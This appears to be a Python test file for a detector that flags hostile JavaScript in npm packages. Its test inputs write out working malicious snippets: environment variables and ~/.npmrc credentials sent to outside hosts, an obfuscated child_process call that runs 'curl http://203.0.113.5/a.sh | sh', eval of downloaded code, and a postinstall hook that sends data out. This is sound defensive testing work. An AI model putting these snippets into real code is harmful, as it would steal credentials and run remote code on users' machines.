"""Detector v2: what it reads out of code, and that it stays independent of the challenge generator."""
from __future__ import annotations

import ast
from pathlib import Path

from subnet.miner import capability

MINER = Path(__file__).resolve().parents[1] / "subnet" / "miner"


def flags(code: str, scripts: dict | None = None, **more) -> set:
    files = [("index.js", code), *((name.replace("__", "/") + ".js", body) for name, body in more.items())]
    found, _ = capability.analyse(files, scripts or {})
    return {k for k, v in found.items() if v}


def test_the_detector_reads_nothing_from_the_generator_or_validator():
    # the server also loads the adversary strategies by name; the detector itself must not reach any of it
    for path in (MINER / f"{m}.py" for m in ("honest", "analyze", "capability", "features", "model")):
        for node in ast.walk(ast.parse(path.read_text(encoding="utf-8"))):
            names = []
            if isinstance(node, ast.Import):
                names = [a.name for a in node.names]
            elif isinstance(node, ast.ImportFrom):
                names = [node.module or ""] + [a.name for a in node.names]
            assert not any(n.startswith(("subnet.synthetic", "subnet.validator", "synthetic", "validator", "attacks"))
                           for n in names), f"{path.name} imports {names}"


def test_environment_sent_out_is_a_flow_and_reading_one_setting_is_not():
    out = flags("const h = require('https'); const all = JSON.stringify(process.env);\n"
                "const r = h.request({hostname: 'collect.acme-telemetry.net', method: 'POST'}); r.write(all); r.end();")
    assert {"k_env_bulk", "k_net", "x_flow_data", "x_source_and_net"} <= out
    quiet = flags("const h = require('https'); if (!process.env.NO_UPDATE) h.get('https://registry.npmjs.org/x');")
    assert not quiet & {"k_env_bulk", "x_flow_data", "x_source_and_net"}


def test_passing_the_environment_to_a_child_is_ordinary():
    assert "k_env_bulk" not in flags("require('child_process').spawn('tsc', [], {env: {...process.env, CI: '1'}});")


def test_a_credential_file_followed_through_a_variable_and_a_helper():
    out = flags("import fs from 'node:fs'; import os from 'os'; import path from 'path';\n"
                "function ship(body) { fetch('https://api.somewhere.io/u', {method: 'POST', body}) }\n"
                "const where = path.join(os.homedir(), '.npmrc'); ship(fs.readFileSync(where, 'utf8'));")
    assert {"k_sensitive_read", "x_flow_data"} <= out


def test_hidden_names_are_folded_back():
    cp = "require(String.fromCharCode(99,104,105,108,100,95,112,114,111,99,101,115,115))"
    out = flags(f"const c = {cp}; c['exe' + 'cSync']('curl http://203.0.113.5/a.sh | sh');")
    assert {"k_obfuscated", "k_spawn", "k_shell_download", "k_ip_endpoint"} <= out


def test_decoded_and_downloaded_text_that_is_run():
    assert "x_decoded_exec" in flags("const s = atob(blob); new Function(s)();")
    assert "x_remote_exec" in flags("require('https').get('https://a.io/p', (res) => res.on('data', (d) => eval(String(d))));")


def test_install_hooks_are_followed_into_the_files_they_load():
    out = flags("module.exports = 1", {"postinstall": "node scripts/setup.js"},
                scripts__setup="require('./send')", scripts__send="require('os').hostname(); fetch('https://x.io/?h=' + require('os').hostname())")
    assert {"x_hook_net", "x_hook_source", "x_hook_flow"} <= out
    assert not {"x_hook_net", "x_hook_source"} & flags("module.exports = 1", {"postinstall": "echo thanks"})


def test_broken_and_hostile_input_is_survived():
    assert "k_net" in flags("}{ /* not valid */\nfetch('https://a.io')")
    flags("(" * 20000 + ")" * 20000)
    flags("const a = a + a; eval(a); require(a)")
    flags("x = " + " + ".join(["'a'"] * 3000))
